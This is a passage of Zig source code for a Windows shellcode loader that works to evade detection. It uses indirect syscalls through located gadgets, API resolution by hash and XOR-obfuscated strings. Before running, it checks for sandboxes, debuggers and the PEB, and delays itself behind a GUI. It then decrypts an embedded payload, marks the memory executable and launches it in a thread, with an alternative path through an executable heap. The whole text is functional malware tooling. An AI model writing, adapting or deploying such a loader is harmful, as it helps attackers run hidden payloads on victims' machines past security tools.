    const gadget = findSyscallGadget(@ptrCast(pNtAlloc)) orelse {
        dbg("Failed to find syscall gadget", .{});
        return null;
    };
    dbg("Syscall ready: SSN=0x{X}, Gadget=0x{X}", .{ ssn, gadget });

    var addr: ?*anyopaque = null;
    var region_size: usize = size;
    const status = syscall_Alloc(ssn, gadget, @ptrFromInt(0xFFFFFFFFFFFFFFFF), &addr, 0, &region_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (status != 0) {
        dbg("NtAllocateVirtualMemory failed with NTSTATUS 0x{X}", .{status});
        return null;
    }
    if (addr) |a| {
        dbg("Memory allocated at: 0x{X}", .{@intFromPtr(a)});
    }
    return addr;
}

fn launchShellcode(address: *anyopaque, size: usize) void {
    dbg("Launching shellcode at {*}", .{address});
    const pVP: V_PROT = @ptrCast(resolveAPI(H_KERNEL32, H_VIRTUALPROTECT) orelse return);
    const pCT: C_THREAD = @ptrCast(resolveAPI(H_KERNEL32, H_CREATETHREAD) orelse return);
    const pWF: W_OBJECT = @ptrCast(resolveAPI(H_KERNEL32, H_WAITFORSINGLEOBJECT) orelse return);
    const pCH: C_HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CLOSEHANDLE) orelse return);

    var old: u32 = 0;
    if (pVP(address, size, PAGE_EXECUTE_READ, &old) == 0) {
        dbg("VirtualProtect to EXECUTE_READ failed", .{});
        return;
    }
    dbg("Memory protection set to EXECUTE_READ", .{});
    if (pCT(null, 0, address, null, 0, null)) |h| {
        dbg("Thread created, waiting for execution...", .{});
        _ = pWF(h, 0xFFFFFFFF);
        _ = pCH(h);
        dbg("Shellcode thread finished", .{});
    } else {
        dbg("CreateThread failed", .{});
    }
}

fn executeViaHeap(payload: []const u8) void {
    dbg("Attempting Heap-based execution (payload len: {d})", .{payload.len});
    const pHC: H_CREATE = @ptrCast(resolveAPI(H_KERNEL32, H_HEAPCREATE) orelse return);
    const pHA: H_ALLOC = @ptrCast(resolveAPI(H_KERNEL32, H_HEAPALLOC) orelse return);
    const pHD: H_DESTROY = @ptrCast(resolveAPI(H_KERNEL32, H_HEAPDESTROY) orelse return);
    const pCT: C_THREAD = @ptrCast(resolveAPI(H_KERNEL32, H_CREATETHREAD) orelse return);
    const pWF: W_OBJECT = @ptrCast(resolveAPI(H_KERNEL32, H_WAITFORSINGLEOBJECT) orelse return);

    const hHeap = pHC(HEAP_CREATE_ENABLE_EXECUTE, 0, 0) orelse {
        dbg("HeapCreate failed", .{});
        return;
    };
    dbg("Executable heap created: 0x{X}", .{@intFromPtr(hHeap)});

    const pMem = pHA(hHeap, 0, payload.len) orelse {
        dbg("HeapAlloc failed", .{});
        _ = pHD(hHeap);
        return;
    };
    dbg("Memory allocated from heap: 0x{X}", .{@intFromPtr(pMem)});

    const dest = @as([*]u8, @ptrCast(pMem))[0..payload.len];
    @memcpy(dest, payload);
    dbg("Payload copied to heap", .{});

    if (pCT(null, 0, pMem, null, 0, null)) |hThread| {
        dbg("Thread created from heap memory, waiting...", .{});
        _ = pWF(hThread, 0xFFFFFFFF);
        const pCH: C_HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CLOSEHANDLE) orelse return);
        _ = pCH(hThread);
        dbg("Heap-based execution finished", .{});
    } else {
        dbg("CreateThread failed for heap-based execution", .{});
    }

    dbg("Destroying private heap...", .{});
    _ = pHD(hHeap);
}

pub fn main() void {
    dbg("Loader started", .{});
    var arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_impl.deinit();
    const arena = arena_impl.allocator();

    const pLL: *const fn ([*:0]const u16) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("LoadLibraryW")) orelse return);
    
    var b_s32: [32]u16 = undefined;
    const s_s32 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"), 0x50);
    _ = pLL(deobf(s_s32.len, s_s32, 0x50, &b_s32));
    
    var b_u32: [32]u16 = undefined;
    const s_u32 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"), 0x50);
    _ = pLL(deobf(s_u32.len, s_u32, 0x50, &b_u32));

    init_app_config();
    if (!verify_env()) {
        dbg("Environment verification failed", .{});
        return;
    }
    if (!preflight()) {
        dbg("Preflight check failed", .{});
        return;
    }
    if (!checkPebQuick()) {
        dbg("PEB check failed", .{});
        return;
    }
    if (!sandbox_check()) {
        dbg("Sandbox check failed", .{});
        return;
    }
    dbg("Running GUI lifecycle delay...", .{});
    run_gui_lifecycle();
    if (is_debugged()) {
        dbg("Anti-debug triggered", .{});
        return;
    }

    dbg("Embedding payload...", .{});
    const RAW_XOR_PAYLOAD = @embedFile("loader_xor.enc");
    const shellcode_len = RAW_XOR_PAYLOAD.len / 9;

    const addr = allocateMemoryIndirect(shellcode_len) orelse return;
    const dest = @as([*]u8, @ptrCast(addr))[0..shellcode_len];
    processPayload(arena, RAW_XOR_PAYLOAD, dest) catch {
        dbg("Payload processing failed", .{});
        return;
    };

    launchShellcode(addr, shellcode_len);
    @memset(dest, 0);
    dbg("Loader finished cleanup", .{});
}

